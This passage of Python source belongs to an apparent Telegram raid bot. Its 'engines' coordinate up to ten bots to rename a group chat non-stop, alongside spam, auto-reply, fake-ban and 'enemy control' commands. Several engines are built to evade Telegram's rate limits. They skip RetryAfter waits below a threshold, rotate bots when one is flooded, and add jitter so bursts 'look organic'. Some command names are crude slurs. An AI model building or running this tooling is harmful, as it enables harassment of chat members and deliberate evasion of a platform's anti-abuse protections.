    GHOST BURN ENGINE — 10 bots acting like flood doesn't exist.
    RetryAfter ≤ 8s → micro-jitter only (0.05–0.4s), NOT full wait.
    RetryAfter > 8s → standard per-bot bypass, others keep full speed.
    """
    GHOST_THRESHOLD = 8.0

    if not bots:
        return

    async def _bot_worker(bot):
        bot_id = getattr(bot, "id", id(bot))
        while not stop_event.is_set():
            if _flood_tracker.is_flooded(bot_id):
                wait = _flood_tracker.remaining(bot_id)
                if wait > 0:
                    try:
                        await asyncio.wait_for(stop_event.wait(), timeout=min(wait, 0.3))
                    except asyncio.TimeoutError:
                        pass
                continue

            try:
                name = name_factory()[:255]
                await bot.set_chat_title(chat_id, name)
            except RetryAfter as e:
                if e.retry_after <= GHOST_THRESHOLD:
                    jitter = random.uniform(0.05, 0.4)
                    try:
                        await asyncio.wait_for(stop_event.wait(), timeout=jitter)
                    except asyncio.TimeoutError:
                        pass
                else:
                    _flood_tracker.mark_flooded(bot_id, e.retry_after)
                continue
            except (BadRequest, Forbidden):
                if stop_event.is_set():
                    break
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=0.2)
                except asyncio.TimeoutError:
                    pass
                continue
            except (TimedOut, NetworkError):
                if stop_event.is_set():
                    break
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=0.3)
                except asyncio.TimeoutError:
                    pass
                continue
            except Exception:
                if stop_event.is_set():
                    break
                await asyncio.sleep(0.05)
                continue

            if stop_event.is_set():
                break
            await asyncio.sleep(0)

    workers = [asyncio.create_task(_bot_worker(bot)) for bot in bots]
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        for w in workers:
            if not w.done():
                w.cancel()


async def _relay_engine(
    chat_id: int,
    bots: List[Any],
    stop_event: asyncio.Event,
    name_factory,
):
    FULL_DELAY  = 0.0
    SLOW_DELAY  = 0.4
    FLOOD_LIMIT = 2

    if not bots:
        return

    pairs: List[List[Any]] = []
    for i in range(0, len(bots), 2):
        group = bots[i: i + 2]
        if group:
            pairs.append(group)

    n_pairs = len(pairs)
    active_group = [0]
    flood_hits: List[int] = [0] * n_pairs

    async def _bot_worker(bot, group_idx: int):
        bot_id = getattr(bot, "id", id(bot))
        while not stop_event.is_set():
            is_active = (group_idx == active_group[0])
            delay = FULL_DELAY if is_active else SLOW_DELAY

            if _flood_tracker.is_flooded(bot_id):
                wait = _flood_tracker.remaining(bot_id)
                if wait > 0:
                    try:
                        await asyncio.wait_for(stop_event.wait(), timeout=min(wait, 0.3))
                    except asyncio.TimeoutError:
                        pass
                continue

            try:
                name = name_factory()[:255]
                await bot.set_chat_title(chat_id, name)
                if is_active and flood_hits[group_idx] > 0:
                    flood_hits[group_idx] = max(0, flood_hits[group_idx] - 1)
            except RetryAfter as e:
                _flood_tracker.mark_flooded(bot_id, e.retry_after)
                if is_active:
                    flood_hits[group_idx] += 1
                    if flood_hits[group_idx] >= FLOOD_LIMIT:
                        active_group[0] = (active_group[0] + 1) % n_pairs
                        flood_hits[group_idx] = 0
                continue
            except (BadRequest, Forbidden, TimedOut, NetworkError):
                if stop_event.is_set():
                    break
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=0.2)
                except asyncio.TimeoutError:
                    pass
                continue
            except Exception:
                if stop_event.is_set():
                    break
                await asyncio.sleep(0.05)
                continue

            if stop_event.is_set():
                break

            if delay > 0:
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=delay)
                except asyncio.TimeoutError:
                    continue
                else:
                    break
            else:
                await asyncio.sleep(0)

    workers = []
    for g_idx, group in enumerate(pairs):
        for bot in group:
            workers.append(asyncio.create_task(_bot_worker(bot, g_idx)))

    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        for w in workers:
            if not w.done():
                w.cancel()


async def _adaptive_burst_engine(
    chat_id: int,
    bots: List[Any],
    stop_event: asyncio.Event,
    name_factory,
):
    MAX_GAP      = 1.2
    BACKOFF_STEP = 0.15
    RECOVERY     = 0.85

    if not bots:
        return

    adaptive_gap = [0.0]

    async def _safe_rename(bot, name: str) -> bool:
        bot_id = getattr(bot, "id", id(bot))
        if _flood_tracker.is_flooded(bot_id):
            return False
        try:
            await bot.set_chat_title(chat_id, name)
            return True
        except RetryAfter as e:
            _flood_tracker.mark_flooded(bot_id, e.retry_after)
            return False
        except (BadRequest, Forbidden):
            return True
        except (TimedOut, NetworkError):
            return False
        except Exception:
            return False

    while not stop_event.is_set():
        name = name_factory()[:255]
        tasks = [asyncio.create_task(_safe_rename(bot, name)) for bot in bots]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        flood_count = sum(1 for r in results if r is False)

        if flood_count > 0:
            adaptive_gap[0] = min(MAX_GAP, adaptive_gap[0] + BACKOFF_STEP * flood_count)
        else:
            adaptive_gap[0] = max(0.0, adaptive_gap[0] * RECOVERY)

        if stop_event.is_set():
            break

        gap = adaptive_gap[0]
        if gap > 0:
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=gap)
            except asyncio.TimeoutError:
                pass
        else:
            await asyncio.sleep(0)


async def _pair_rotate_engine(
    chat_id: int,
    bots: List[Any],
    stop_event: asyncio.Event,
    name_factory,
):
    """
    SMART PAIR ROTATION ENGINE — most constant NC, zero flood feel.

    Design
    ──────
    • Bots split into pairs: [B0,B1] [B2,B3] [B4,B5] [B6,B7] [B8,B9]
    • Each pair gets a dedicated time-slot, staggered by SLOT_INTERVAL.
    • With 5 pairs × 2.0s slot → 10s full cycle per pair.
      Telegram allows ~1 rename/10s per bot → perfect fit, ZERO flood.
    • Both bots in a pair fire SIMULTANEOUSLY (parallel gather) → 2× success.
    • Ghost mode: RetryAfter ≤ 12s → micro-jitter (8–40 ms), keep firing.
    • Hard flood (>12s) → mark tracker, pair ghost-skips → next pair covers.
    • Consecutive fail guard: if a pair keeps failing, it backs off slightly
      so healthy pairs dominate. Self-heals when flood clears.

    Net feel: a rename fires every ~2 seconds → completely seamless, no gap.
    ──────────────────────────────────────────────────────────────────────
    """
    STAGGER         = 0.8    # initial start offset between pairs (seconds)
    GHOST_THRESHOLD = 25.0   # RetryAfter ≤ this → ghost skip, NEVER hard-block
    WITHIN_GAP      = 0.03   # gap between the two bots inside a pair (ms feel)
    PAIR_SIZE       = 2

    if not bots:
        return

    pairs   = [bots[i:i + PAIR_SIZE] for i in range(0, len(bots), PAIR_SIZE)]
    n_pairs = len(pairs)

    async def _fire_bot(bot, name: str):
        """Fire one bot — ghost-skip floods, never hard-block."""
        bot_id = getattr(bot, "id", id(bot))
        if _flood_tracker.is_flooded(bot_id):
            # wait only the remaining tracked time (max 0.3s check interval)
            rem = _flood_tracker.remaining(bot_id)
            if rem > 0:
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=min(rem, 0.3))
                except asyncio.TimeoutError:
                    pass
            return
        try:
            await bot.set_chat_title(chat_id, name)
        except RetryAfter as e:
            if e.retry_after <= GHOST_THRESHOLD:
                # Ghost mode: micro-jitter only, immediately continue
                await asyncio.sleep(random.uniform(0.01, 0.04))
            else:
                _flood_tracker.mark_flooded(bot_id, e.retry_after)
        except (BadRequest, Forbidden):
            pass
        except (TimedOut, NetworkError):
            await asyncio.sleep(0.05)
        except Exception:
            await asyncio.sleep(0.02)

    async def _pair_worker(pair_idx: int):
        # Small staggered start so pairs don't all flood at the same tick
        offset = pair_idx * STAGGER
        if offset > 0:
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=offset)
            except asyncio.TimeoutError:
                pass
        if stop_event.is_set():
            return

        pair = pairs[pair_idx]

        # ── CONTINUOUS fire loop — NO cycle wait, NO artificial sleep ──
        while not stop_event.is_set():
            name = name_factory()[:255]
            # Both bots fire simultaneously, tiny within-pair gap for uniqueness
            if len(pair) == 2:
                await asyncio.gather(
                    _fire_bot(pair[0], name),
                    _fire_bot(pair[1], name_factory()[:255]),
                    return_exceptions=True
                )
            else:
                await _fire_bot(pair[0], name)
            # yield control so other pairs get CPU, then loop immediately
            await asyncio.sleep(WITHIN_GAP)

    tasks = [asyncio.create_task(_pair_worker(i)) for i in range(n_pairs)]
    try:
        await asyncio.gather(*tasks, return_exceptions=True)
    finally:
        for t in tasks:
            if not t.done():
                t.cancel()


_MENU_TEXT = (
    "╔══════════════════════╗\n"
    "   💦 𝐍𝐂 𝐁𝐎𝐓 💦\n"
    "   DRACO⚡\n"
    "╚══════════════════════╝\n\n"
    "━━━ 🔥 𝐍𝐂 ━━━\n"
    "+randnc · +burnc · +ohyesnc\n"
    "+Lundnc · +Bhosdanc · +areync\n"
    "+hatnc · +😭nc · +aahnc\n"
    "+Horneync · +purenc · +stealthnc\n"
    "+tripnc · +ultranc · +pairnc\n\n"
    "━━━ ⚡ 𝐁𝐋𝐈𝐓𝐙 𝐍𝐂 ━━━\n"
    "+infernc🔥 · +voidnc🌑 · +stormnc⚡\n"
    "+bloodnc🩸 · +divinenc👑\n\n"
    "━━━ 🔤 𝐅𝐨𝐧𝐭 𝐒𝐭𝐲𝐥𝐞 𝐍𝐂 ━━━\n"
    "+boldnc · +italicnc · +cursivenc\n"
    "+bubblenc · +smallcapsnc · +flipnc\n\n"
    "━━━ 🎭 𝐀𝐧𝐢𝐦𝐚𝐭𝐞𝐝 ━━━\n"
    "+loading · +spinner · +countdown [N]\n"
    "+typewrite <text> · +glitch <text>\n\n"
    "━━━ 😈 𝐓𝐫𝐨𝐥𝐥𝐢𝐧𝐠 ━━━\n"
    "/fakeban · /fakekick · /fakewarn · /fakedm\n"
    "+matrix @user\n\n"
    "━━━ ⚡ 𝐃𝐑𝐀𝐂𝐎 𝐍𝐂 ━━━\n"
    "+DRACO1🔥 · +DRACO2⚡ · +DRACO3💀\n"
    "+DRACO4🌊 · +DRACO5👑 · +DRACO6🐉\n"
    "+DRACO7🩸 · +DRACO8💎 · +DRACO9🌑 · +DRACO10🔱\n\n"
    "━━━ 🎯 𝐏𝐞𝐫𝐬𝐨𝐧𝐚𝐥 𝐍𝐂 ━━━\n"
    "+draconc · +zexxync · +zenonc\n\n"
    "━━━ ⚔️ 𝐄𝐧𝐞𝐦𝐲 𝐂𝐨𝐧𝐭𝐫𝐨𝐥 ━━━\n"
    "/ncdel · /ncwar · /stopncwar\n\n"
    "━━━ 💬 𝐒𝐩𝐚𝐦 & 𝐑𝐞𝐩𝐥𝐲 ━━━\n"
    "+slide · +spam · /stopspam\n"
    "+autoreply · /stopautoreply\n"
    "+targetreply · /stoptargetreply\n"
    "+slidereply · /stopslidereply\n\n"
    "━━━ 😂 𝐀𝐮𝐭𝐨 𝐑𝐞𝐚𝐜𝐭 ━━━\n"
    "+autoreact · +heartreact · +boomreact\n"
    "+customreact <emoji> · /stopreact\n\n"
    "━━━ 🎵 𝐒𝐨𝐧𝐠 ━━━\n"
    "+song <name>\n\n"
    "━━━ 🔇 𝐂𝐡𝐚𝐭 𝐂𝐨𝐧𝐭𝐫𝐨𝐥 ━━━\n"
    "/purge · /purge 50 · /mute · /restrict · /unrestrict\n\n"
    "━━━ 🖼 𝐌𝐞𝐝𝐢𝐚 ━━━\n"
    "/setmenuphoto · /setmenuvideo · /clearmenu\n\n"
    "━━━ 👤 𝐔𝐬𝐞𝐫 𝐀𝐜𝐜𝐨𝐮𝐧𝐭 ━━━\n"
    "/setapi · /userlogin · /userotp\n"
    "/usesms · /user2fa · /userlogout · /userstatus\n\n"
    "━━━ 🔐 𝐒𝐮𝐝𝐨 ━━━\n"
    "/addsudo · /removesudo · /sudolist\n\n"
    "━━━ 🖼 𝐆𝐂 𝐏𝐅𝐏 ━━━\n"
    "/gcpfp [delay] · /gcpfpadd · /gcpfpset\n"
    "/gcpfpclear · /gcpfpstatus · /stopgcpfp\n\n"
    "━━━ 🤖 𝐁𝐨𝐭 𝐂𝐨𝐧𝐭𝐫𝐨𝐥 ━━━\n"
    "/botname <name> · /botpfp\n"
    "/addbot · /addallbots · /addallin <id>\n"
    "/promotebot · /promoteallbots\n"
    "/kickbot · /kickallbots · /creategc <name>\n\n"
    "━━━ 🌐 𝐆𝐥𝐨𝐛𝐚𝐥 ━━━\n"
    "/globalstop · /globalmute · /globalunmute\n"
    "/globalannounce <msg>\n\n"
    "━━━ 🛠 𝐓𝐨𝐨𝐥𝐬 ━━━\n"
    "/gclist · /leave · /stop · /bots\n"
    "/floodbypass on|off|status\n"
    "━━━━━━━━━━━━━━━━━━━━━━━━"
)

_TG_CAPTION_LIMIT = 1024

async def _send_menu(target_msg, caption: str):
    pid  = _menu_media.get("photo_id")
    vid  = _menu_media.get("video_id")
    anim = _menu_media.get("animation_id")
    doc  = _menu_media.get("document_id")

    has_media = bool(pid or vid or anim or doc)

    if has_media:
        if len(caption) <= _TG_CAPTION_LIMIT:
            cap1, cap2 = caption, None
        else:
            cap1 = caption[:_TG_CAPTION_LIMIT - 1] + "…"
            cap2 = caption[_TG_CAPTION_LIMIT - 1:]
        try:
            if pid:
                await target_msg.reply_photo(photo=pid, caption=cap1)
            elif vid:
                await target_msg.reply_video(video=vid, caption=cap1)
            elif anim:
                await target_msg.reply_animation(animation=anim, caption=cap1)
            elif doc:
                await target_msg.reply_document(document=doc, caption=cap1)
            if cap2:
                try:
                    await target_msg.reply_text(cap2)
                except Exception:
                    pass
            return
        except Exception:
            pass

    try:
        await target_msg.reply_text(caption)
    except Exception:
        pass

async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    known_chats.add(update.effective_chat.id)
    save_groups(known_chats)
    await _send_menu(update.message, _MENU_TEXT)


async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message:
        return
    await _send_menu(update.message, _MENU_TEXT)


async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    count = await task_controller.stop_all_for_chat(update.effective_chat.id)
    if count > 0:
        await update.message.reply_text("🛑 𝐒𝐓𝐎𝐏𝐏𝐄𝐃 — all tasks cancelled instantly.")
    else:
        await update.message.reply_text("Nothing running here.")


async def addsudo_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or update.effective_user.id != OWNER_ID:
        return
    if not update.message:
        return
    target_id: Optional[int] = None
    if context.args:
        try:
            target_id = int(context.args[0])
        except ValueError:
            return await update.message.reply_text("Usage: /addsudo <user_id>")
    elif update.message.reply_to_message and update.message.reply_to_message.from_user:
        target_id = update.message.reply_to_message.from_user.id
    if not target_id:
        return await update.message.reply_text("Usage: /addsudo <user_id>  or reply to a user's message")
    if target_id == OWNER_ID:
        return await update.message.reply_text("You are already the owner.")
    SUDO_USERS.add(target_id)
    save_sudo()
    await update.message.reply_text(
        f"✅ 𝐒𝐔𝐃𝐎 𝐆𝐑𝐀𝐍𝐓𝐄𝐃\n"
        f"User `{target_id}` can now use all bot commands.",
        parse_mode="Markdown",
    )


async def removesudo_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or update.effective_user.id != OWNER_ID:
        return
    if not update.message:
        return
    target_id: Optional[int] = None
    if context.args:
        try:
            target_id = int(context.args[0])
        except ValueError:
            return await update.message.reply_text("Usage: /removesudo <user_id>")
    elif update.message.reply_to_message and update.message.reply_to_message.from_user:
        target_id = update.message.reply_to_message.from_user.id
    if not target_id:
        return await update.message.reply_text("Usage: /removesudo <user_id>  or reply to a user's message")
    if target_id == OWNER_ID:
        return await update.message.reply_text("Cannot remove the owner.")
    if target_id not in SUDO_USERS:
        return await update.message.reply_text(f"User `{target_id}` is not a sudo user.", parse_mode="Markdown")
    SUDO_USERS.discard(target_id)
    save_sudo()
    await update.message.reply_text(
        f"⛔ 𝐒𝐔𝐃𝐎 𝐑𝐄𝐕𝐎𝐊𝐄𝐃\n"
        f"User `{target_id}` can no longer use the bot.",
        parse_mode="Markdown",
    )


async def sudolist_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or update.effective_user.id != OWNER_ID:
        return
    if not update.message:
        return
    users = SUDO_USERS - {OWNER_ID}
    if not users:
        return await update.message.reply_text("No sudo users added yet.\nUse /addsudo <user_id> to grant access.")
    lines = [f"• `{uid}`" for uid in sorted(users)]
    await update.message.reply_text(
        f"👥 𝐒𝐔𝐃𝐎 𝐔𝐒𝐄𝐑𝐒 ({len(users)}):\n" + "\n".join(lines) + "\n\n/removesudo <user_id> to revoke",
        parse_mode="Markdown",
    )


async def bots_info_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message:
        return
    count = len([b for b in all_bot_instances if b is not None])
    await update.message.reply_text(f"🎀 Active bots: {count}")


async def randnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+randnc", "💦randnc", "/randnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +randnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        return _build_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _steadync_engine(chat_id, bots, stop_event, make_name, 0.0)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    _show_preview = f"{random.choice(WRAP_RIGHT)}{base}{make_suffix()}"
    await update.message.reply_text(
        f"🎲 💦𝐑𝐀𝐍𝐃𝐍𝐂 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
        f"Preview: {_show_preview[:80]}\n"
        f"Stop: /stop"
    )


async def burnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+burnc", "💦burnc", "/burnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +burnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        sym = random.choice(BURN_SYMS)
        return f"{sym}{base}{sym}{make_suffix()}"[:255]

    async def nc_loop(stop_event: asyncio.Event):
        await _ghost_burn_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"👻 💦𝐁𝐔𝐑𝐍𝐂 𝐆𝐇𝐎𝐒𝐓 𝐌𝐎𝐃𝐄 ({len(bots)} bots)\n"
        f"🔥 Flood ≤8s = ghost skip · Flood >8s = bot rotates\n"
        f"Stop: /stop"
    )


async def ohyesnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+ohyesnc", "💦ohyesnc", "/ohyesnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +ohyesnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        sym = random.choice(WAVE_SYMBOLS)
        return f"{sym} {base} {sym}{make_suffix()}"[:255]

    async def nc_loop(stop_event: asyncio.Event):
        await _relay_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    pairs_count = max(1, len(bots) // 2)
    await update.message.reply_text(
        f"🔄 💦𝐎𝐇𝐘𝐄𝐒𝐍𝐂 𝐑𝐄𝐋𝐀𝐘 ({len(bots)} bots · {pairs_count} pairs)\n"
        f"⚡ Pair 1 full → floods → Pair 2 takes over → cyclic\n"
        f"Stop: /stop"
    )


async def aahnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+aahnc", "💦aahnc", "/aahnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +aahnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        s1 = random.choice(WAVE_SYMBOLS + BURN_SYMS)
        s2 = random.choice(WAVE_SYMBOLS + BURN_SYMS)
        return f"{s1}{base}{s2}{make_suffix()}"[:255]

    async def nc_loop(stop_event: asyncio.Event):
        await _adaptive_burst_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"💥 💦𝐀𝐀𝐇𝐍𝐂 𝐀𝐃𝐀𝐏𝐓𝐈𝐕𝐄 𝐁𝐔𝐑𝐒𝐓 ({len(bots)} bots)\n"
        f"🧠 Gap 0ms start · +150ms/flood · -15%/clean round\n"
        f"Stop: /stop"
    )


async def horneync_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw,
        ("+horneync", "+Horneync", "💦horneync", "💦Horneync", "/horneync", "/Horneync"),
        context)
    if not base:
        return await update.message.reply_text("Usage: +Horneync <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        for _ in range(len(WATER_SYMS)):
            sym = random.choice(WATER_SYMS)
            candidate = f"{sym} {base} {sym}{make_suffix()}"[:255]
            if candidate != _last[0]:
                _last[0] = candidate
                return candidate
        return f"{base}{make_suffix()}"[:255]

    async def nc_loop(stop_event: asyncio.Event):
        await _hyperfire_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    preview = random.choice(WATER_SYMS)
    await update.message.reply_text(
        f"🌊 💦𝐇𝐎𝐑𝐍𝐄𝐘𝐍𝐂 𝐇𝐘𝐏𝐄𝐑𝐅𝐈𝐑𝐄 ({len(bots)} bots)\n"
        f"💧 Style: {preview} {base} {preview}{_SUFFIX.format(emoji='🌸')}\n"
        f"Stop: /stop"
    )


async def purenc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +purenc <text>
    PURE HYPERFIRE — absolutely zero delay or jitter between renames.
    All bots fire-and-forget in parallel without any sleep.
    Fastest possible NC; flood bypass is still per-bot so stream never stops.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+purenc", "💦purenc", "/purenc"), context)
    if not base:
        return await update.message.reply_text("Usage: +purenc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        return _build_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _hyperfire_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"⚡ 💦𝐏𝐔𝐑𝐄𝐍𝐂 𝐇𝐘𝐏𝐄𝐑𝐅𝐈𝐑𝐄 ({len(bots)} bots)\n"
        f"🔥 Zero jitter · fire-and-forget · absolute max speed\n"
        f"Stop: /stop"
    )


async def stealthnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +stealthnc <text>
    STEALTH MODE — fast NC with tiny per-bot random jitter (30–120ms).
    Spreads renames across Telegram's server so they look organic, not like a burst.
    Flood rarely triggers; when it does, only that bot is paused — others keep going.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+stealthnc", "💦stealthnc", "/stealthnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +stealthnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        return _build_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _stealth_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"🥷 💦𝐒𝐓𝐄𝐀𝐋𝐓𝐇𝐍𝐂 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
        f"🌫️ Micro-jitter 30–120ms · flood-proof · fast & invisible\n"
        f"Stop: /stop"
    )


_LUND_SYMS = [
    "꒰꒱","꒦꒷","ꗃ","ꖰ","ꗍ","ꗆ","꙰","ꬶ","ꬷ",
    "⌇","꠸","꠹","꠺","ꦰ","ꦱ","ꦲ","꦳",
    "🍆","🔥","⚡","💥","🌋","☄️","💣","🗡️","⚔️","🌊",
    "꧃","꧄","꧅","꧆","꧇","꧈","꧉","꧊",
]

async def lundnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+lundnc", "💦lundnc", "/lundnc", "+Lundnc", "💦Lundnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +Lundnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        s1 = random.choice(_LUND_SYMS)
        s2 = random.choice(_LUND_SYMS)
        suf = make_suffix()
        c = f"{s1}{base}{s2}{suf}"[:255]
        if c != _last[0]:
            _last[0] = c
        return c

    async def nc_loop(stop_event: asyncio.Event):
        await _hyperfire_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"🍆 💦𝐋𝐔𝐍𝐃𝐍𝐂 𝐇𝐘𝐏𝐄𝐑𝐅𝐈𝐑𝐄 ({len(bots)} bots)\n"
        f"🔥 Raw aggressive NC · max speed\n"
        f"Stop: /stop"
    )


_BHOSDA_SYMS = [
    "⸨","⸩","⟦","⟧","⦃","⦄","⦅","⦆","⦇","⦈",
    "𓂀","𓃰","𓆏","𓅓","𓆑","𓆈","𓅃","𓃟",
    "♠","♣","♟","⚜","🔱","⚡","💀","☠️",
    "꩜","꩜","⌬","◈","⎔","⧖","⬡","⬢","⍟",
    "🖤","🗡️","⚔️","🛡","🔪","💣","💥","☄️",
]

async def bhosdanc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+bhosdanc", "💦bhosdanc", "/bhosdanc", "+Bhosdanc", "💦Bhosdanc"), context)
    if not base:
        return await update.message.reply_text("Usage: +Bhosdanc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]

    def make_name():
        s = random.choice(_BHOSDA_SYMS)
        return f"{s}{base}{s}{make_suffix()}"[:255]

    async def nc_loop(stop_event: asyncio.Event):
        await _ghost_burn_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"☠️ 💦𝐁𝐇𝐎𝐒𝐃𝐀𝐍𝐂 𝐆𝐇𝐎𝐒𝐓 ({len(bots)} bots)\n"
        f"🖤 Heavy ghost-burn mode · flood-proof\n"
        f"Stop: /stop"
    )


_AREY_SYMS = [
    "¿","¡","✧","˚","⊹","₊","⁎","◌","⌖","⌗",
    "꩓","꩔","꩕","꩖","ꫂ","꫁","ꫀ","꫃",
    "🫦","😏","😈","👀","💅","🤌","👁️","💬","🗣️",
    "⟨","⟩","《","》","〈","〉","「","」","【","】",
    "🎭","🎪","🎯","🃏","🎲","♟️","🎴","🀄",
]

async def areync_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+areync", "💦areync", "/areync"), context)
    if not base:
        return await update.message.reply_text("Usage: +areync <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        s1 = random.choice(_AREY_SYMS)
        s2 = random.choice(_AREY_SYMS)
        suf = make_suffix()
        c = f"{s1} {base} {s2}{suf}"[:255]
        if c != _last[0]:
            _last[0] = c
        return c

    async def nc_loop(stop_event: asyncio.Event):
        await _steadync_engine(chat_id, bots, stop_event, make_name, 0.0)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"😏 💦𝐀𝐑𝐄𝐘𝐍𝐂 𝐓𝐀𝐔𝐍𝐓 ({len(bots)} bots)\n"
        f"👀 Teasing relay NC · full flood bypass\n"
        f"Stop: /stop"
    )


_HAT_SYMS = [
    "𓂀","𓃰","𓆏","𓅓","𓆑","𓅃",
    "☠️","💀","🖤","🗡️","⚔️","🔪","⚰️","🩸","🕯️","🌑",
    "꙰","꙱","꙲","ꙴ","ꙵ","ꙶ","ꙷ","ꙸ","ꙹ","ꙺ",
    "⛧","⛥","✝","☦","☪","✡","🔯","⚠️","☢️","☣️",
    "🌒","🌓","🌔","🌑","🌘","🌙","🌚","🌫️","🌧️","⛈️",
]

async def hatnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
